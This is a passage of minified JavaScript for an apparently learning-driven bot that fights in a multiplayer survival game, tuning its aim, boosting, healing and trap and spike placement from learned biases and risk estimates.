            bUTrapBias += Math.max(-7, Math.min(7, (bUNN.actions.trap || 0) * 2.9));
            bUSpikeBias += Math.max(-7, Math.min(7, (bUNN.actions.spike || 0) * 3));
            bUBoostBias += Math.max(-7, Math.min(7, (bUNN.actions.boost || 0) * 2.7));
            bUBatBias += Math.max(-6, Math.min(6, (bUNN.actions.bat || 0) * 2.6));
            bUMusketBias += Math.max(-7, Math.min(7, (bUNN.actions.musket || 0) * 2.8));
            bUHealBias += Math.max(-6, Math.min(6, (bUNN.actions.heal || 0) * 2.4 + (bUNN.actions.food || 0) * 1.5))
        }
        let bUContinuousBias = Math.max(-12, Math.min(24, bUDpsBias * .45 + bUChainBias * .38 + botContinuousDamageLearn * .22));
        bUSwordBias += bUContinuousBias * .28;
        bUTrapBias += bUContinuousBias * .32;
        bUSpikeBias += bUContinuousBias * .34;
        bUMusketBias += bUContinuousBias * .24;
        if (botScreenVisionEnabled && J && J.target) {
            let botVisionSeenNow = !!(botVisionNow && botVisionNow.visible && botVisionLock);
            if (!botVisionSeenNow) {
                bUTrapBias -= 2.2, bUSpikeBias -= 2.8, bUBoostBias -= 2.4, bUMusketBias -= 1.3, bUHealBias += 1.2
            } else if (botVisionNow && botVisionNow.score > .34) bUSwordBias += .9, bUMusketBias += .8, bUBoostBias += .55
        }
        let botDeathCtx = {
                inTrap: !!botSelfTrapped,
                enemyTrapped: !!F,
                explosive: !!(botExplosiveStaticDanger || botEnemyExplosiveDanger),
                stuck: !!(botStuckSince && Q - botStuckSince > (A.isSnow ? 820 : 560)),
                water: botWouldEnterWater(J.nx, J.ny, 92),
                holdingFood: !!botHoldingFood
            }, botDeathRiskSword = botDeathRiskForCurrent(J, "sword", botDeathCtx),
            botDeathRiskTrap = botDeathRiskForCurrent(J, "trap", botDeathCtx),
            botDeathRiskSpike = botDeathRiskForCurrent(J, "spike", botDeathCtx),
            botDeathRiskBoost = botDeathRiskForCurrent(J, "boost", botDeathCtx),
            botDeathRiskBat = botDeathRiskForCurrent(J, "bat", botDeathCtx),
            botDeathRiskHeal = botDeathRiskForCurrent(J, "heal", botDeathCtx),
            botDeathRiskPeak = Math.max(botDeathRiskSword, botDeathRiskTrap, botDeathRiskSpike, botDeathRiskBoost, botDeathRiskBat, botDeathRiskHeal),
            botDeathRiskPenalty = Math.max(0, botDeathRiskPeak - 3.4);
        if (botDeathRiskPenalty > 0) {
            bUTrapBias -= Math.min(8, botDeathRiskTrap * .2 + botDeathRiskPenalty * .1);
            bUSpikeBias -= Math.min(8, botDeathRiskSpike * .22 + botDeathRiskPenalty * .09);
            bUBoostBias -= Math.min(9, botDeathRiskBoost * .24 + botDeathRiskPenalty * .1);
            bUBatBias -= Math.min(7, botDeathRiskBat * .2 + botDeathRiskPenalty * .06);
            bUSwordBias -= Math.min(5, botDeathRiskSword * .08);
            bUHealBias += Math.min(6, botDeathRiskPenalty * .22 + (botDeathCtx.explosive ? 1.4 : 0))
        }
        let botDeathPreventMode = botDeathRiskPeak > 7.2 && (A.health || 1) < .9;
        let botTrapRingTargetId = J.target && J.target.id !== void 0 ? J.target.id : -1;
        if (enemyOnOwnTrap) {
            let botTrapRingSpikeCap = 2,
                botTrapRingSpikeCapReached = botFightSpikeCount >= botTrapRingSpikeCap;
            if (botTrapRingLock === "" || botTrapRingLockTargetId !== botTrapRingTargetId) {
                let T = Math.random();
                botTrapRingLock = T < .02 ? "spike" : T < .99 ? "sword" : "mix";
                botTrapRingLockTargetId = botTrapRingTargetId
            }
            if (botTrapRingLock === "spike" && J.dist < 260 && Math.random() < .96) botTrapRingLock = "sword";
            let botTrapRangedAvail = !!botPreferredTrapRangedItem();
            if (botTrapSniperTargetId !== botTrapRingTargetId) botTrapSniperPlan = botTrapRangedAvail && J.dist > 205 && Math.random() < .08, botTrapSniperTargetId = botTrapRingTargetId, botTrapSniperPlaced = 0, botLastTrapSniperAt = 0; else if (!botTrapSniperPlan && botTrapSniperPlaced === 0 && botTrapRangedAvail && Q - botLastTrapSniperAt > 260 && J.dist > 215 && Math.random() < .04) botTrapSniperPlan = !0;
            if (botTrapRingSpikeCapReached) {
                botTrapRingLock = "sword";
                if (botTrapRangedAvail && J.dist > 220 && Math.random() < .45) botTrapSniperPlan = !0
            }
            if (!botTrapSniperPlan && botTrapRangedAvail && botFightSpikeCount >= 2 && J.dist > 230 && Math.random() < .3) botTrapSniperPlan = !0;
        } else if (botTrapRingLock !== "" || botTrapRingLockTargetId !== -1) botTrapRingLock = "", botTrapRingLockTargetId = -1;
        if (!enemyOnOwnTrap && (botTrapSniperPlan || botTrapSniperTargetId !== -1 || botTrapSniperPlaced > 0 || botLastTrapSniperAt > 0)) botTrapSniperPlan = !1, botTrapSniperTargetId = -1, botTrapSniperPlaced = 0, botLastTrapSniperAt = 0;
        let botLeadInitial = botLeadDirection(J, Q, Q < botBoostRideUntil || botPlaceHoldType === "boost"),
            M = botLeadInitial.x, N = botLeadInitial.y;
        if (!Number.isFinite(M) || !Number.isFinite(N) || Math.abs(M) + Math.abs(N) < 0.05) {
            if (Q - botWanderUpdatedAt > 120 || botWanderX === 0 && botWanderY === 0) {
                botWanderUpdatedAt = Q;
                let T = Math.random() * Math.PI * 2;
                botWanderX = Math.cos(T), botWanderY = Math.sin(T)
            }
            M = botWanderX, N = botWanderY
        }
        if (botMultiThreatActive) {
            let T = 0, D = 0, C = 0;
            for (let E = 0; E < botFightThreats.length; E++) {
                let u = botFightThreats[E];
                if (!u || !u.target || u.dist > 360) continue;
                T += u.nx, D += u.ny, C++
            }
            if (C > 1) {
                let E = Math.hypot(T, D) || 1, u = T / E, I = D / E, P = M * .62 + u * .38, X = N * .62 + I * .38,
                    U = Math.hypot(P, X) || 1;
                M = P / U, N = X / U
            }
        }
        let botAimBlend = Q < botBoostRideUntil ? .72 : botMultiThreatActive ? .44 : .58, botSmoothAim = botApplyAimSmoothing(M, N, botAimBlend);
        M = botSmoothAim.x, N = botSmoothAim.y;
        let botBatTrapTarget = !enemyOnOwnTrap ? botNearestOwnTrapToEnemy(J, 168) : null,
            botBatTrapDx = 0, botBatTrapDy = 0, botBatTrapLen = 0, botBatTrapNx = 0, botBatTrapNy = 0, botBatTrapAlign = -2;
        if (botBatTrapTarget && botBatTrapTarget.target && J.target) {
            botBatTrapDx = botBatTrapTarget.target.x - J.target.x, botBatTrapDy = botBatTrapTarget.target.y - J.target.y, botBatTrapLen = Math.hypot(botBatTrapDx, botBatTrapDy) || 1, botBatTrapNx = botBatTrapDx / botBatTrapLen, botBatTrapNy = botBatTrapDy / botBatTrapLen, botBatTrapAlign = M * botBatTrapNx + N * botBatTrapNy
        }
        if (J.target && J.target.id !== void 0) {
            if (botFightUtilityTargetId !== J.target.id) {
                botFightUtilityTargetId = J.target.id, botFightTrapCount = 0, botFightSpikeCount = 0, botTrapSniperPlan = !1, botTrapSniperTargetId = -1, botTrapSniperPlaced = 0, botLastTrapSniperAt = 0, botPostTrapSwordUntil = 0
            }
        } else if (botFightUtilityTargetId !== -1 && Q >= botTrackedLostUntil) {
            botFightUtilityTargetId = -1, botFightTrapCount = 0, botFightSpikeCount = 0, botTrapSniperPlan = !1, botTrapSniperTargetId = -1, botTrapSniperPlaced = 0, botLastTrapSniperAt = 0, botPostTrapSwordUntil = 0
        }
        let canSwordSwingNow = !!(J.target && J.dist < 245),
            botEnemyHpNowEarly = J.target ? Math.max(0, Math.min(1, J.target.health || 1)) : 1,
            botEnemyHoldingFoodNow = !!(J.target && J.target.item && J.target.item.isFood),
            botEnemyNotHealingNow = !!(J.target && !botEnemyHoldingFoodNow),
            botEnemyLowHpNow = botEnemyHpNowEarly <= .58,
            botEnemyPunishBase = !!(J.target && ((botEnemyLowHpNow && botEnemyNotHealingNow) || botEnemyHpNowEarly <= .36));
        let botEnemyTargetIdNow = J.target && J.target.id !== void 0 ? J.target.id : -1;
        if (botEnemyTargetIdNow !== botEnemyNoHealTargetId) {
            botEnemyNoHealTargetId = botEnemyTargetIdNow;
            botEnemyNoHealSince = 0;
            botEnemyNoHealConfirmedUntil = 0
        }
        if (botEnemyTargetIdNow !== -1) if (botEnemyHoldingFoodNow) botEnemyNoHealSince = 0, botEnemyNoHealConfirmedUntil = 0; else {
            if (!botEnemyNoHealSince) botEnemyNoHealSince = Q;
            if (Q - botEnemyNoHealSince >= 500) botEnemyNoHealConfirmedUntil = Q + 260
        } else botEnemyNoHealSince = 0, botEnemyNoHealConfirmedUntil = 0;
        let botEnemyNotHealingHalfSec = !!(botEnemyTargetIdNow !== -1 && !botEnemyHoldingFoodNow && ((botEnemyNoHealSince && Q - botEnemyNoHealSince >= 500) || Q < botEnemyNoHealConfirmedUntil)),
            botEnemyNoHealPunish = !!(botEnemyNotHealingHalfSec && (botEnemyLowHpNow || botEnemyHpNowEarly < .76));
        botEnemyPunishBase = !!(J.target && (botEnemyNoHealPunish || botEnemyHpNowEarly <= .36));
        let W = botPlaceHoldType && Q < botPlaceHoldUntil;
        let botCanBoostNow = botCanAfford("Booster"), botBoostResourceReady = botCanBoostNow;
        let botSpikeItemName = botPreferredSpikeItem(), botTrapItemName = botPreferredTrapItem(), botBoostItemName = botPreferredBoostItem();
        if (!botHealingNow && W) {
            if (botPlaceHoldType === "trap") botSelectTrapSlot(botTrapItemName); else if (botPlaceHoldType === "spike") botSelectSpikeSlot(botSpikeItemName); else if (botPlaceHoldType === "boost") botSelectBoostSlot(botBoostItemName); else if (botPlaceHoldType === "sniper") e6(sY.Digit0), botSelectItem("Sniper")
        } else if (!botHealingNow) {
            botPlaceHoldType = "", botPlaceHoldUntil = 0;
            if (Q < botBoostRideUntil) e6(sY.Digit3); else e6(sY.Digit2), botSelectPreferredSword()
        } else if (Q >= botPlaceHoldUntil) botPlaceHoldType = "", botPlaceHoldUntil = 0;
        let boostDirLen = Math.hypot(botBoostRideX, botBoostRideY) || 1, boostDirX = botBoostRideX / boostDirLen,
            boostDirY = botBoostRideY / boostDirLen, boostFrontDot = M * boostDirX + N * boostDirY,
            boostSpikeFocus = Q - botLastBoostAt < 1700 && J.dist < 320 && boostFrontDot > -0.1;
        let botNeedsBoostCombo = botInFight && !F && !boostSpikeFocus && J.dist > 230 && (botFightSpikeCount < 2 || botFightTrapCount < 2);
        let botFightAction = botHealingNow ? "heal" : botHoldingFood ? "food" : Q < botBoostRideUntil ? "boost" : "sword";
        let botFightLearnContext = bU;
        let botBoostAimLock = !1, botBoostAimX = M, botBoostAimY = N;
        let botBoostSpikeRiskNow = botBoostSpikeRisk(M, N, Math.min(560, Math.max(240, J.dist + 70))),
            botBoostSpikeRiskLimit = Math.max(0.35, 1.8 - Math.max(0, botBoostSpikeLearn) * 0.08),
            botBoostPathSafe = botBoostSpikeRiskNow <= botBoostSpikeRiskLimit,
            botUtilityHpSafe = !botCanHealNow || !botMustHealFull && Y > Math.max(0.76, fightHealThreshold - 0.02) && !(botRecentDanger && Y < .86),
            botCannonThreatField = botNearbyCannonThreat(560), botSniperThreatField = botNearbyEnemySniperThreat(620),
            botCannonAvoidBias = Math.max(0, botHazardTypeBias("cannon")), botSniperAvoidBias = Math.max(0, botHazardTypeBias("sniper")),
            botRangedFieldScore = botCannonThreatField.score * .78 + botSniperThreatField.score * .92 + botCannonAvoidBias * .75 + botSniperAvoidBias * .85,
            botRangedBoostSafe = botRangedFieldScore < (7.6 + Math.max(0, botCombatLearn) * 0.08 + (botPlanMode === "anti_ranged" ? 1.4 : 0)),
            botViewScaleNow = A.skin && A.skin.viewScale === 2 ? 1.2 : 1,
            botQuarterScreenBoostDist = Math.max(130, Math.min(v.SCREEN_WIDTH_REF * botViewScaleNow, v.SCREEN_HEIGHT_REF * botViewScaleNow) / 6),
            botOpenSpaceBoostDist = Math.max(110, botQuarterScreenBoostDist - 30),
            botBoostMinDist = Math.max(120, botQuarterScreenBoostDist - 8),
            botEnemyTooCloseForBoost = J.dist < botBoostMinDist,
            botBoostLaneOpen = botBoostOpenSpaceOk(J, botQuarterScreenBoostDist),
            botBoostLaneOpenNear = botBoostOpenSpaceOk(J, botOpenSpaceBoostDist),
            botBoostLearnGate = bUBoostBias * .7 + bUSpikeBias * .25 + bUTrapBias * .25 + botBoostSpikeLearn * .14,
            botBoostLearnPass = botBoostLearnGate >= 6 || botBoostLearnGate >= -3 && Math.random() < Math.max(0.05, Math.min(0.42, 0.14 + botBoostLearnGate * 0.01)),
            botBoostReadyBase = botBoostCooldownReady(Q, A.isSnow ? 1250 : 980),
            botBoostReadyFast = botBoostCooldownReady(Q, A.isSnow ? 520 : 420),
            botBoostReadyOpen = botBoostCooldownReady(Q, A.isSnow ? 700 : 560),
            botBoostReadyLong = botBoostCooldownReady(Q, A.isSnow ? 1120 : 940),
            enemyTrapRingDiscourage = enemyOnOwnTrap && canSwordSwingNow,
            canUseTrapUtility = (botPlaceHoldType === "trap" || !botHealingNow && (botUtilityHpSafe || Math.random() < Math.max(0.34, Math.min(0.99, 0.84 + bUTrapBias * 0.026 + Math.max(0, botTrapLearn) * 0.0045)))) && (!enemyTrapRingDiscourage || Math.random() < .2),
            canUseSpikeUtility = (!botHealingNow && (botUtilityHpSafe || F || boostSpikeFocus || Math.random() < Math.max(0.26, Math.min(0.92, 0.55 + bUSpikeBias * 0.018 + Math.max(0, botSpikeLearn) * 0.0055)))) && (!enemyTrapRingDiscourage || Math.random() < .22),
            canUseBoostUtility = (botBoostResourceReady || botNeedsBoostCombo) && !boostSpikeFocus && !botHealingIntent && botUtilityHpSafe && !F && !botEnemyTooCloseForBoost && J.dist >= botOpenSpaceBoostDist && botBoostReadyBase && botCanBoostNow && (bUBoostBias > -14 || botNeedsBoostCombo || J.dist > botQuarterScreenBoostDist + 36) && botPathClearToTarget(J, Math.min(600, Math.max(280, J.dist - 22))) && botBoostPathSafe && botRangedBoostSafe && (botBoostLaneOpen || botBoostLaneOpenNear) && (botBoostLearnPass || botEnemyPunishBase && J.dist > 185),
            canUseBatUtility = !botHealingNow && Q - botLastBatAt > 120 && J.dist < 150;
        if (bUNN && bUNN.actions) {
            let bNNTrapOpt = Number(bUNN.actions.trap || 0), bNNSpikeOpt = Number(bUNN.actions.spike || 0),
                bNNBoostOpt = Number(bUNN.actions.boost || 0), bNNBatOpt = Number(bUNN.actions.bat || 0);
            if (!canUseTrapUtility && bNNTrapOpt > .18 && !botHealingNow && !enemyTrapRingDiscourage) canUseTrapUtility = !0;
            if (!canUseSpikeUtility && bNNSpikeOpt > .16 && !botHealingNow && (!enemyTrapRingDiscourage || bNNSpikeOpt > .32)) canUseSpikeUtility = !0;
            if (!canUseBatUtility && bNNBatOpt > .24 && !botHealingNow && Q - botLastBatAt > 110 && J.dist < 160) canUseBatUtility = !0;
            if (!canUseBoostUtility && bNNBoostOpt > .26 && (botBoostResourceReady || botNeedsBoostCombo) && !boostSpikeFocus && !botHealingIntent && botUtilityHpSafe && !F && !botEnemyTooCloseForBoost && J.dist >= botOpenSpaceBoostDist && botBoostReadyBase && botCanBoostNow && botPathClearToTarget(J, Math.min(600, Math.max(280, J.dist - 22))) && botBoostPathSafe && botRangedBoostSafe && (botBoostLaneOpen || botBoostLaneOpenNear)) canUseBoostUtility = !0
        }
        if (!canUseTrapUtility && !canUseSpikeUtility && !canUseBoostUtility && !canUseBatUtility) {
            botPlaceHoldType = "", botPlaceHoldUntil = 0;
            if (canSwordSwingNow) l.Space = !0
        }
        let botTrainFightLock = !!(botTrainModeLock && J && J.target && J.target.id === botTrainTargetId),
            botTrainLevelNow = botTrainFightLock ? botTrainTargetLevel(J) : 1,
            botTrainEase = botTrainFightLock ? Math.max(0, Math.min(1, 1 - botTrainLevelNow)) : 0,
            ownSpikeNearby = botOwnSpikeCountNearSelf(F ? 150 : 130), ownTrapNearby = botOwnTrapCountNearSelf(F ? 170 : 145),
            spikeSafetyPenalty = Math.min(0.44, ownSpikeNearby * 0.11),
            swordUseBias = Math.max(0.02, Math.min(0.1, 0.045 + bUSwordBias * 0.003 + Math.max(0, botCombatLearn) * 0.0015)),
            trapSpikeChance = Math.max(0.38, Math.min(0.92, 0.64 + botSpikeLearn * 0.01 + botCombatLearn * 0.003 - spikeSafetyPenalty * 0.98)),
            trapSpikeDist = 250 + Math.max(-20, Math.min(40, botSpikeLearn * 5 + botCombatLearn * 3)),
            chaseSpikeDist = 210 + Math.max(-20, Math.min(45, botSpikeLearn * 4 + botCombatLearn * 2)),
            chaseSpikeChance = Math.max(0.18, Math.min(0.66, 0.355 + botSpikeLearn * 0.01 + botCombatLearn * 0.003 - spikeSafetyPenalty * 0.76)),
            trapPlaceChance = Math.max(0.36, Math.min(0.89, 0.59 + botTrapLearn * 0.03 - botCombatLearn * 0.003 - Math.max(0, ownTrapNearby - 1) * 0.04 + Math.max(0, bUActionTrapBias) * .004)),
            trapPlaceCooldown = botCanHealNow ? 260 : 160,
            combatPush = Math.max(-0.25, Math.min(0.25, botCombatLearn * 0.02)),
            minTrapNeeded = Math.max(1, Math.ceil((botFightSpikeCount + 1) * 1.2)),
            trapRatioDeficit = botFightTrapCount < minTrapNeeded,
            trapExperimentMode = botFightTrapCount < 3,
            spikeBootstrap = botFightSpikeCount < 1,
            canSpikeByRatio = F || boostSpikeFocus && botFightSpikeCount < 1 || botFightTrapCount >= Math.ceil((botFightSpikeCount + 1) * 1.1) || spikeBootstrap && botFightTrapCount > 0 || !enemyOnOwnTrap && J.dist < Math.max(112, chaseSpikeDist - 18) && ownSpikeNearby < 2,
            canSpikeTrapped = canUseSpikeUtility && canSpikeByRatio && botCanPlaceSpikeNow(Q, !0),
            canSpikeChase = canUseSpikeUtility && canSpikeByRatio && botCanPlaceSpikeNow(Q, !1),
            trapPlaceDist = Math.max(170, Math.min(230, 198 + botTrapLearn * 2 - Math.max(0, botDangerLearn - 3)));
        if (bUBias !== 0) {
            trapSpikeChance = Math.max(0.24, Math.min(0.82, trapSpikeChance + bUBias * 0.008));
            chaseSpikeChance = Math.max(0.06, Math.min(0.62, chaseSpikeChance + bUBias * 0.007));
            trapPlaceChance = Math.max(0.24, Math.min(0.995, trapPlaceChance - bUBias * 0.012))
        }
        if (bUTrapBias !== 0) trapPlaceChance = Math.max(0.12, Math.min(0.995, trapPlaceChance + bUTrapBias * 0.014));
        if (bUSpikeBias !== 0) {
            trapSpikeChance = Math.max(0.18, Math.min(0.86, trapSpikeChance + bUSpikeBias * 0.008));
            chaseSpikeChance = Math.max(0.04, Math.min(0.68, chaseSpikeChance + bUSpikeBias * 0.009))
        }
        if (bUBoostBias < -8) chaseSpikeChance = Math.max(0.1, chaseSpikeChance - 0.04);
        if (bUSwordBias > 4) trapPlaceChance = Math.max(0.12, trapPlaceChance - 0.05);
        if (bUHealBias > 4 && botCanHealNow) trapPlaceChance = Math.max(0.12, trapPlaceChance - 0.04);
        trapSpikeChance = Math.max(0.12, Math.min(0.92, trapSpikeChance - swordUseBias * 0.55));
        chaseSpikeChance = Math.max(0.03, Math.min(0.82, chaseSpikeChance - swordUseBias * 0.7));
        trapPlaceChance = Math.max(0.08, Math.min(0.995, trapPlaceChance - swordUseBias * 0.4));
        if (botPlanMode === "pressure") chaseSpikeChance += .08, trapPlaceChance -= .04, combatPush += .08;
        else if (botPlanMode === "control") trapPlaceChance += .08, trapPlaceDist += 16, chaseSpikeChance -= .03, combatPush -= .02;
        else if (botPlanMode === "spike_rush") trapSpikeChance += .03, chaseSpikeChance += .05, trapPlaceChance -= .02, combatPush += .02;
        else if (botPlanMode === "trapper") trapPlaceChance += .12, trapPlaceDist += 24, trapPlaceCooldown = Math.max(200, trapPlaceCooldown - 45), chaseSpikeChance -= .02;
        else if (botPlanMode === "boost_chase") canUseBoostUtility = canUseBoostUtility || !F && !botEnemyTooCloseForBoost && J.dist > Math.max(120, botQuarterScreenBoostDist - 10) && botBoostReadyBase && botCanBoostNow && botBoostPathSafe && botRangedBoostSafe && botBoostLaneOpen && botBoostLearnPass, chaseSpikeChance += .04, combatPush += .03;
        else if (botPlanMode === "anti_ranged") trapPlaceChance += .08, canUseBoostUtility = canUseBoostUtility || !botEnemyTooCloseForBoost && J.dist > Math.max(120, botQuarterScreenBoostDist - 14) && botBoostReadyBase && botCanBoostNow && botBoostPathSafe && botRangedBoostSafe && botBoostLaneOpen && botBoostLearnPass, combatPush += .02;
        else if (botPlanMode === "defensive") trapPlaceChance += .06, chaseSpikeChance -= .06, combatPush -= .1;
        else if (botPlanMode === "finish") chaseSpikeChance += .06, trapPlaceChance -= .05, combatPush += .08;
        else if (botPlanMode === "reset") trapPlaceChance -= .04, chaseSpikeChance -= .04, combatPush -= .06;
        if (botEnemyPunishBase && !enemyOnOwnTrap) trapPlaceChance = Math.max(0.08, trapPlaceChance - 0.1), trapSpikeChance = Math.max(0.12, trapSpikeChance - 0.08), chaseSpikeChance = Math.max(0.06, chaseSpikeChance - 0.08), combatPush = Math.min(0.32, combatPush + 0.08);
        trapSpikeChance = Math.max(0.22, Math.min(0.94, trapSpikeChance));
        chaseSpikeChance = Math.max(0.12, Math.min(0.8, chaseSpikeChance));
        trapPlaceChance = Math.max(0.28, Math.min(0.995, trapPlaceChance));
        trapPlaceDist = Math.max(150, Math.min(270, trapPlaceDist));
        combatPush = Math.max(-0.32, Math.min(0.32, combatPush));
        if (botDeathPreventMode) {
            let T = Math.min(.22, botDeathRiskPenalty * .016), D = Math.min(.2, botDeathRiskPenalty * .014),
                C = Math.min(.16, botDeathRiskPenalty * .012);
            trapPlaceChance = Math.max(0.08, trapPlaceChance - T);
            chaseSpikeChance = Math.max(0.08, chaseSpikeChance - D);
            trapSpikeChance = Math.max(0.14, trapSpikeChance - C);
            combatPush = Math.max(-0.32, combatPush - Math.min(.16, botDeathRiskPenalty * .01));
            if (botCanHealNow && (A.health || 1) < .92) botForceHealUntil = Math.max(botForceHealUntil, Q + 280)
        }
        if (trapExperimentMode) {
            trapPlaceChance = Math.max(trapPlaceChance, 0.69);
            trapPlaceCooldown = Math.min(trapPlaceCooldown, 200)
        }
        if (F) {
            if (enemyOnOwnTrap) trapSpikeChance = Math.max(0.12, Math.min(0.42, trapSpikeChance - 0.26));
            else trapSpikeChance = Math.max(0.18, Math.min(0.38, trapSpikeChance - 0.28))
        }
        if (enemyOnOwnTrap) {
            trapSpikeChance = Math.max(0.04, Math.min(0.2, trapSpikeChance - 0.38));
            chaseSpikeChance = Math.max(0.05, Math.min(0.22, chaseSpikeChance - 0.25));
            trapPlaceChance = Math.max(0.03, Math.min(0.18, trapPlaceChance - 0.28));
            trapPlaceCooldown = Math.max(trapPlaceCooldown, 420)
        }
        if (spikeBootstrap) {
            trapSpikeChance = Math.max(trapSpikeChance, 0.56);
            chaseSpikeChance = Math.max(chaseSpikeChance, 0.36)
        }
        if (enemyOnOwnTrap) {
            trapSpikeChance = Math.min(trapSpikeChance, 0.18);
            chaseSpikeChance = Math.min(chaseSpikeChance, 0.2);
            trapPlaceChance = Math.min(trapPlaceChance, 0.14)
        }
        if (boostSpikeFocus && !enemyOnOwnTrap) {
            trapSpikeChance = Math.max(trapSpikeChance, 0.62);
            chaseSpikeChance = Math.max(chaseSpikeChance, 0.46);
            trapPlaceChance = Math.min(trapPlaceChance, 0.2)
        }
        if (botTrainFightLock && botTrainEase > 0.01) {
            let T = botTrainEase;
            trapSpikeChance = Math.max(0.05, trapSpikeChance * (1 - T * .58));
            chaseSpikeChance = Math.max(0.04, chaseSpikeChance * (1 - T * .52));
            trapPlaceChance = Math.max(0.08, trapPlaceChance * (1 - T * .48));
            trapPlaceCooldown = Math.min(760, Math.round(trapPlaceCooldown + 260 * T));
            trapSpikeDist = Math.max(120, Math.round(trapSpikeDist - 88 * T));
            chaseSpikeDist = Math.max(105, Math.round(chaseSpikeDist - 76 * T));
            combatPush = Math.max(-0.36, Math.min(0.26, combatPush - .22 * T))
        }
        if (trapRatioDeficit && !enemyOnOwnTrap) trapPlaceChance = Math.max(trapPlaceChance, 0.69);
        let trapHoldActive = botPlaceHoldType === "trap",
            forceSpikeLearnNow = !trapHoldActive && !trapExperimentMode && ((spikeBootstrap && botPlanMode === "spike_rush" && botFightTrapCount > 0 && canSpikeChase && J.dist < chaseSpikeDist + 16 && ZQ >= 20 && VQ >= 5) || boostSpikeFocus && canSpikeChase && ZQ >= 20 && VQ >= 5 && Math.random() < .45),
            trapPlaceStartDist = trapRatioDeficit || trapExperimentMode ? Math.max(360, trapPlaceDist + 190) : trapPlaceDist + 55,
            trapDistOk = trapHoldActive || J.dist < trapPlaceStartDist,
            botTrapVisionOk = !botScreenVisionEnabled || botVisionLock && ((botVisionNow ? botVisionNow.score : 0) >= .2 || Q - botVisionTargetSeenAt <= 170),
            botSpikeVisionOk = !botScreenVisionEnabled || botVisionLock && ((botVisionNow ? botVisionNow.score : 0) >= .2 || Q - botVisionTargetSeenAt <= 170),
            blockChaseSpikeForTrap = (trapRatioDeficit || trapExperimentMode || botFightTrapCount <= botFightSpikeCount) && !enemyTrapReadyForSpike && !boostSpikeFocus && J.dist >= Math.max(112, chaseSpikeDist - 18),
            trapAllowWhenEnemyNearTrap = trapRatioDeficit || trapExperimentMode || botFightTrapCount === 0,
            trapRollOk = trapHoldActive || trapRatioDeficit || Math.random() < trapPlaceChance,
            needTrapNow = botTrapVisionOk && !enemyOnOwnTrap && !F && !boostSpikeFocus && ownTrapNearby < 5 && J.dist > 64 && J.dist < trapPlaceDist + 72,
            needSpikeNow = botSpikeVisionOk && !enemyOnOwnTrap && (enemyTrapReadyForSpike || boostSpikeFocus && botFightSpikeCount < 1 || forceSpikeLearnNow || J.dist < Math.max(104, chaseSpikeDist - 10) && ownSpikeNearby < 3),
            freeSpikeChance = Math.max(0.1, Math.min(0.36, 0.175 + (!boostSpikeFocus ? 0.045 : 0) + botSpikeLearn * 0.005 + botCombatLearn * 0.002 - spikeSafetyPenalty * 0.34 - swordUseBias * 0.36)),
            canFreeSpike = needSpikeNow && !enemyTrapReadyForSpike && !boostSpikeFocus && forceSpikeLearnNow && canUseSpikeUtility && botCanPlaceSpikeNow(Q, !1) && ZQ >= 20 && VQ >= 5 && (botPlanMode === "spike_rush" || J.target && (J.target.health || 1) < .72) && Math.random() < freeSpikeChance,
            generalSpikeContext = bU + "|mode:general_spike",
            generalSpikeLearnBias = botUtilityLearnBias(generalSpikeContext + "|a:spike") + botActionMemoryBias(generalSpikeContext, "spike"),
            generalSpikeDist = Math.max(126, Math.min(242, chaseSpikeDist + 28)),
            generalSpikeChance = Math.max(.08, Math.min(.76, .2 + bUSpikeBias * .01 + generalSpikeLearnBias * .013 + botSpikeLearn * .005 + botCombatLearn * .002 + (botEnemyPunishBase ? .06 : 0) - spikeSafetyPenalty * .42 - swordUseBias * .28)),
            generalSpikeWindow = !enemyOnOwnTrap && !enemyTrapReadyForSpike && !forceSpikeLearnNow && !boostSpikeFocus && canUseSpikeUtility && botSpikeVisionOk && botCanPlaceSpikeNow(Q, !1) && Q - botLastSpikeAt > Math.max(300, trapPlaceCooldown + 110) && ZQ >= 20 && VQ >= 5 && ownSpikeNearby < 2 && J.dist > 96 && J.dist < generalSpikeDist,
            canGeneralPvpSpike = generalSpikeWindow && (botPlanMode === "spike_rush" || botPlanMode === "pressure" || botEnemyPunishBase || Math.random() < generalSpikeChance),
            botEnemyRunAwayVel = J.target && J.target.id === botTrackedEnemyId ? botTrackedEnemyVx * J.nx + botTrackedEnemyVy * J.ny : 0,
            botEnemyRunningAway = !!(J.target && (botEnemyRunAwayVel > (J.target.isSnow ? .055 : .07) || J.dist > 220 && botEnemyRunAwayVel > .04)),
            boostComboSetup = enemyOnOwnTrap || F || forceSpikeLearnNow || needTrapNow || needSpikeNow || canFreeSpike || ownSpikeNearby > 0 || ownTrapNearby > 0 || botNeedsBoostCombo,
            boostComboReady = boostComboSetup && botBoostLearnPass,
            forceRunawayBoostNow = botInFight && !botHealingNow && !botEnemyTooCloseForBoost && botCanBoostNow && botEnemyRunningAway && J.dist >= botOpenSpaceBoostDist && botBoostReadyFast && botPathClearToTarget(J, Math.min(700, Math.max(280, J.dist - 6))) && botBoostPathSafe && botRangedBoostSafe && (botBoostLaneOpen || botBoostLaneOpenNear) && boostComboReady,
            forcePunishBoostNow = botInFight && !botHealingNow && !botEnemyTooCloseForBoost && !enemyOnOwnTrap && !F && botEnemyPunishBase && botEnemyNotHealingNow && botCanBoostNow && J.dist >= Math.max(130, botOpenSpaceBoostDist - 14) && botBoostReadyFast && botPathClearToTarget(J, Math.min(660, Math.max(260, J.dist - 10))) && (botBoostPathSafe || botBoostSpikeRiskNow < botBoostSpikeRiskLimit + .35) && botRangedBoostSafe && (botBoostLaneOpen || botBoostLaneOpenNear),
            forceOpenSpaceBoost = botInFight && !botHealingNow && !botEnemyTooCloseForBoost && !enemyOnOwnTrap && !F && botCanBoostNow && J.dist >= botQuarterScreenBoostDist && botBoostReadyOpen && botPathClearToTarget(J, Math.min(680, Math.max(280, J.dist - 10))) && botBoostPathSafe && botRangedBoostSafe && (botBoostLaneOpen || botBoostLaneOpenNear) && boostComboReady,
            forceOpenSpaceNearBoost = botInFight && !botHealingNow && !botEnemyTooCloseForBoost && !enemyOnOwnTrap && !F && botCanBoostNow && J.dist >= botOpenSpaceBoostDist && J.dist < botQuarterScreenBoostDist + 18 && botBoostReadyFast && botPathClearToTarget(J, Math.min(620, Math.max(260, J.dist - 14))) && (botBoostPathSafe || botBoostSpikeRiskNow < botBoostSpikeRiskLimit + .35) && botRangedBoostSafe && (botBoostLaneOpenNear || botBoostLaneOpen),
